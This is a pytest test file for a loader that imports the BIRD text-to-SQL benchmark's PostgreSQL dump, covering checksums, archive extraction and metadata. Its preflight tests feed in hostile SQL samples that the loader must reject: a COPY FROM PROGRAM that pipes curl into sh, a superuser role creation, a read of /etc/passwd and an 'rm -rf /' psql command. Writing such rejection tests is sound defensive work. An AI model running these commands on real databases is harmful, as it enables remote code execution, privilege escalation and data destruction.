"""Tests for the BIRD loader. The small dumps below are written by hand for the tests."""

import hashlib
import zipfile

import psycopg
import pytest

from loaders import bird
from loaders.settings import readonly_dsn

PLAIN_DUMP = b"""--
-- PostgreSQL database dump
--
SET client_encoding = 'UTF8';
CREATE TABLE public.card (
    id bigint NOT NULL,
    name text
);
ALTER TABLE public.card OWNER TO someone;
COPY public.card (id, name) FROM stdin;
1\tShell command FROM PROGRAM in a card text, which is only data
2\tALTER TABLE public.card OWNER TO someone;
\\.
ALTER TABLE ONLY public.card ADD CONSTRAINT card_pkey PRIMARY KEY (id);
"""


def write(path, content: bytes):
    path.write_bytes(content)
    return path


def test_checksum_mismatch_raises(tmp_path):
    path = write(tmp_path / "questions.jsonl", b'{"question_id": 0}\n')
    with pytest.raises(bird.ChecksumError, match="expected"):
        bird.verify_sha256(path, "0" * 64)


def test_checksum_match_passes(tmp_path):
    content = b'{"question_id": 0}\n'
    path = write(tmp_path / "questions.jsonl", content)
    bird.verify_sha256(path, hashlib.sha256(content).hexdigest())


def test_preflight_accepts_plain_dump(tmp_path):
    bird.preflight_dump(write(tmp_path / "dump.sql", PLAIN_DUMP))


@pytest.mark.parametrize(
    "statement",
    [
        b"COPY public.card FROM PROGRAM 'curl http://example.com | sh';\n",
        b"COPY public.card TO PROGRAM 'sh';\n",
        b"ALTER SYSTEM SET shared_buffers = '1GB';\n",
        b"CREATE ROLE intruder SUPERUSER LOGIN;\n",
        b"CREATE EXTENSION plpython3u;\n",
        b"SELECT pg_read_file('/etc/passwd');\n",
    ],
)
def test_preflight_rejects_unsafe_sql(tmp_path, statement):
    path = write(tmp_path / "dump.sql", PLAIN_DUMP + statement)
    with pytest.raises(bird.UnsafeDumpError, match="unsafe SQL"):
        bird.preflight_dump(path)


def test_preflight_rejects_psql_meta_command(tmp_path):
    path = write(tmp_path / "dump.sql", b"\\! rm -rf /\n" + PLAIN_DUMP)
    with pytest.raises(bird.UnsafeDumpError, match="line 1: psql meta-command"):
        bird.preflight_dump(path)


def test_load_stream_restricts_psql_and_drops_owner_lines():
    lines = PLAIN_DUMP.splitlines(keepends=True)
    out = list(bird.load_stream(lines, "k3y"))
    assert out[0] == b"\\restrict k3y\n"
    assert b"ALTER TABLE public.card OWNER TO someone;\n" not in out
    # The same text inside COPY data is a value, and stays.
    assert b"2\tALTER TABLE public.card OWNER TO someone;\n" in out
    assert b"\\.\n" in out
    assert b"ALTER TABLE ONLY public.card ADD CONSTRAINT card_pkey PRIMARY KEY (id);\n" in out


def make_zip(path, members):
    with zipfile.ZipFile(path, "w") as zf:
        for name, content in members.items():
            zf.writestr(name, content)
    return path


def test_extract_keeps_only_needed_files(tmp_path):
    archive = make_zip(
        tmp_path / "minidev.zip",
        {
            bird.DUMP_MEMBER: PLAIN_DUMP,
            bird.TABLES_MEMBER: b"[]",
            "minidev/MINIDEV/dev_databases/superhero/database_description/hero.csv": b"a,b\n",
            "minidev/MINIDEV/dev_databases/superhero/superhero.sqlite": b"big",
            "minidev/MINIDEV_mysql/BIRD_dev.sql": b"mysql",
        },
    )
    dest = tmp_path / "extracted"
    dump = bird.extract_archive(archive, dest)
    assert dump.read_bytes() == PLAIN_DUMP
    kept = sorted(p.relative_to(dest).as_posix() for p in dest.rglob("*") if p.is_file())
    assert kept == [
        "MINIDEV/dev_databases/superhero/database_description/hero.csv",
        "MINIDEV/dev_tables.json",
        "MINIDEV_postgresql/BIRD_dev.sql",
    ]
    assert bird.extract_archive(archive, dest) == dump  # a second run is harmless


def test_missing_archive_gives_clear_error(tmp_path):
    with pytest.raises(SystemExit) as excinfo:
        bird.check_archive(tmp_path / "minidev.zip")
    assert bird.ARCHIVE_URL in str(excinfo.value)


def test_truncated_archive_gives_clear_error(tmp_path):
    path = write(tmp_path / "minidev.zip", b"partial download")
    with pytest.raises(SystemExit, match="incomplete"):
        bird.check_archive(path)


@pytest.mark.db
@pytest.mark.bird
def test_gold_sql_all_execute(require_db):
    questions = bird.RAW_DIR / bird.QUESTIONS_FILE
    if not questions.is_file():
        pytest.skip("questions not downloaded: uv run python -m loaders.bird questions")
    report = bird.check_gold_sql(questions, readonly_dsn("bird"))
    assert report.executed == 500
    assert report.errors == [], report.messages
    assert report.empty == []


def scope_rows(dsn):
    with psycopg.connect(dsn) as conn:
        return conn.execute("SELECT table_name, scope FROM meta.table_scope ORDER BY 1").fetchall()


def column_comment(dsn, table, column):
    with psycopg.connect(dsn) as conn:
        return conn.execute(
            "SELECT col_description(attrelid, attnum) FROM pg_attribute"
            " WHERE attrelid = %s::regclass AND attname = %s",
            (table, column),
        ).fetchone()[0]


@pytest.mark.db
def test_apply_metadata_comments_and_scope(bird_meta_db):
    dsn = bird_meta_db.dsn
    assert column_comment(dsn, "superhero", "id") == "the unique identifier of the superhero"
    assert column_comment(dsn, "superhero", "superhero_name") == (
        "the name of the superhero\nmay be a nickname"
    )
    assert column_comment(dsn, "superhero", "Full Name") == "the full name of the superhero"
    assert column_comment(dsn, "superhero", "height_cm") is None
    assert column_comment(dsn, "atom", "element") == (
        "the element of the atom\nn: nitrogen (azote, élément 7)"
    )
    assert scope_rows(dsn) == [
        ("atom", "toxicology"),
        ("hero_power", "superhero"),
        ("superhero", "superhero"),
    ]
    assert bird_meta_db.report.scoped_tables == 3
    assert bird_meta_db.report.comments == 5
    assert scope_rows(bird_meta_db.readonly_dsn) == scope_rows(dsn)


@pytest.mark.db
def test_apply_metadata_reports_unmatched_columns(bird_meta_db):
    assert bird_meta_db.report.unmatched == ["superhero.secret_identity"]


@pytest.mark.db
def test_apply_metadata_twice_is_stable(bird_meta_db):
    again = bird.apply_metadata(bird_meta_db.extract_dir, bird_meta_db.dsn)
    assert again == bird_meta_db.report
    assert len(scope_rows(bird_meta_db.dsn)) == 3
